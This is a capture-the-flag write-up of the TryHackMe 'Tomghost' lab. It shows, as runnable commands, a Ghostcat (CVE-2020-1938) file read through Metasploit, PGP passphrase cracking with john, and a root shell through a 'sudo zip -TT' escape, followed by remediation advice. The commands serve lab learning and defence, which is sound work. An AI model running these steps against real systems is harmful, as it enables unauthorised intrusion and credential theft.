# TryHackMe — Tomghost

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Easy |
| **OS** | Linux (Ubuntu 16.04) |
| **Date** | 2026-12-16 |
| **Skills** | Port scanning, Apache Tomcat AJP file read (Ghostcat, CVE-2020-1938), PGP key cracking and decryption, `sudo zip` privilege escalation |

> Flags are redacted, following TryHackMe's write-up guidelines.

## Summary

Apache Tomcat exposes its **AJP connector on 8009**, which is vulnerable to **Ghostcat (CVE-2020-1938)**: an unauthenticated attacker can read files under the web application root. Reading `WEB-INF/web.xml` leaks SSH credentials. In the user's home there's a **PGP-encrypted file and an armored private key**; cracking the key's passphrase and decrypting the file yields a second user's password. That user can run **`/usr/bin/zip` as root with `sudo`**, and zip has a documented shell escape, which gives root.

## 1. Reconnaissance

```bash
sudo nmap -p- --min-rate 1000 -T4 -oN ports.txt <TARGET>
sudo nmap -p 22,53,8009,8080 -sV -sC -oN services.txt <TARGET>
```

| Port | Service | Notes |
|---|---|---|
| 22 | OpenSSH 7.2p2 (Ubuntu) | No credentials yet |
| 53 | tcpwrapped | DNS |
| 8009 | AJP13 (Apache Jserv 1.3) | Tomcat's AJP connector |
| 8080 | Apache Tomcat 9.0.30 | Default Tomcat page |

The combination of **Tomcat + an exposed AJP connector (8009)** is the tell. AJP is Tomcat's binary protocol, normally only used between a front-end web server and Tomcat; exposed to the network on this version it's **Ghostcat (CVE-2020-1938)**.

## 2. Initial access — Ghostcat (CVE-2020-1938)

Ghostcat lets an unauthenticated attacker read arbitrary files inside the web app directory via AJP. Metasploit has a module for it:

```
use auxiliary/admin/http/tomcat_ghostcat
set RHOSTS <TARGET>
run
```

> **Dead end:** my first run reported *"Unable to read file, target may not be vulnerable"* and saved an empty loot file. The cause was my own mistake: I'd left **`RHOSTS` pointing at my own IP** instead of the target. Set the right target, run again, and the module reads and dumps `WEB-INF/web.xml`.

`web.xml` contains a developer note with SSH credentials:

```xml
<!-- ... skyfuck:<REDACTED> ... -->
```

```bash
ssh skyfuck@<TARGET>
```

The user flag is in `skyfuck`'s home.

## 3. Lateral movement — PGP key cracking

`skyfuck`'s home holds two files: `credential.pgp` (a PGP-encrypted message) and `tryhackme.asc` (an ASCII-armored PGP **private key**). Cracking tools run on **my own machine**, not the target, so copy both down with `scp`:

```bash
# run from Kali, not from the SSH session
scp skyfuck@<TARGET>:/home/skyfuck/credential.pgp .
scp skyfuck@<TARGET>:/home/skyfuck/tryhackme.asc .
```

The private key is protected by a passphrase. Convert it to a hash and crack it:

```bash
gpg2john tryhackme.asc > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

Import the key and decrypt the file, entering the cracked passphrase when prompted:

```bash
gpg --import tryhackme.asc
gpg --decrypt credential.pgp
# -> merlin:<REDACTED>
```

The decrypted message gives **merlin**'s password:

```bash
su merlin
```

## 4. Privilege escalation — sudo zip

```bash
sudo -l
# (root : root) NOPASSWD: /usr/bin/zip
```

`merlin` can run **`zip` as root** with no password. zip has a documented shell escape (GTFOBins → *zip → Sudo*): the `-T` (test the archive) and `-TT` (use this command as the "unzip" tester) options run an arbitrary command, as root here. GTFOBins shows it with a `/path/to/temp-file` placeholder for the archive name — substitute a real path:

```bash
sudo zip <any-writable-path> /etc/hosts -T -TT '/bin/sh #'
# whoami -> root
```

The archive just needs to be created (any file works, `/etc/hosts` is the thing being added), and the `-TT` command is what actually runs. The `#` comments out the rest of the command zip appends, so only the shell runs. The root flag is in `/root/root.txt`.

## Attack chain

```
nmap → Tomcat 9.0.30 + AJP 8009
     → Ghostcat (CVE-2020-1938) → read WEB-INF/web.xml → skyfuck SSH creds
     → ssh skyfuck → user.txt + credential.pgp + tryhackme.asc
     → scp to Kali → gpg2john + john (passphrase) → gpg --decrypt → merlin creds
     → su merlin → sudo -l: zip NOPASSWD → GTFOBins zip -TT → root
```

## Root causes and remediation

| Issue | Fix |
|---|---|
| AJP connector exposed on the network | Disable the AJP connector if unused, or bind it to localhost and set a `secret`; upgrade Tomcat (9.0.31+ mitigates Ghostcat) |
| Credentials hard-coded in `web.xml` | Never store secrets in source/config files; use a secrets manager and rotate exposed creds |
| Private key + passphrase crackable with rockyou | Use strong passphrases; don't leave private keys on shared hosts |
| `sudo` on `zip` | Don't grant `sudo` on binaries with shell escapes; scope sudo rules to exact, safe commands |

## Lessons learned

- **Tomcat + AJP 8009 = check for Ghostcat.** The exposed AJP connector is the whole foothold.
- **Check RHOST before blaming the target.** My "not vulnerable" result was my own IP in `RHOSTS`, not a patched box. Read the target line in the output.
- **Crack on your box, not the victim.** `gpg2john`/`john` live on Kali; `scp` the files down first. (I keep having to remember the `scp` direction — it runs *from* the attacker.)
- **`.pgp` is the locked chest, `.asc` is often the key.** Armored = the same PGP data as text instead of binary.
- **GTFOBins `zip`.** `sudo zip <path> /etc/hosts -T -TT '/bin/sh #'` abuses the archive-test option to run a command as root. GTFOBins writes the archive name as a `/path/to/temp-file` placeholder — spot it and swap in a real path rather than pasting it verbatim.
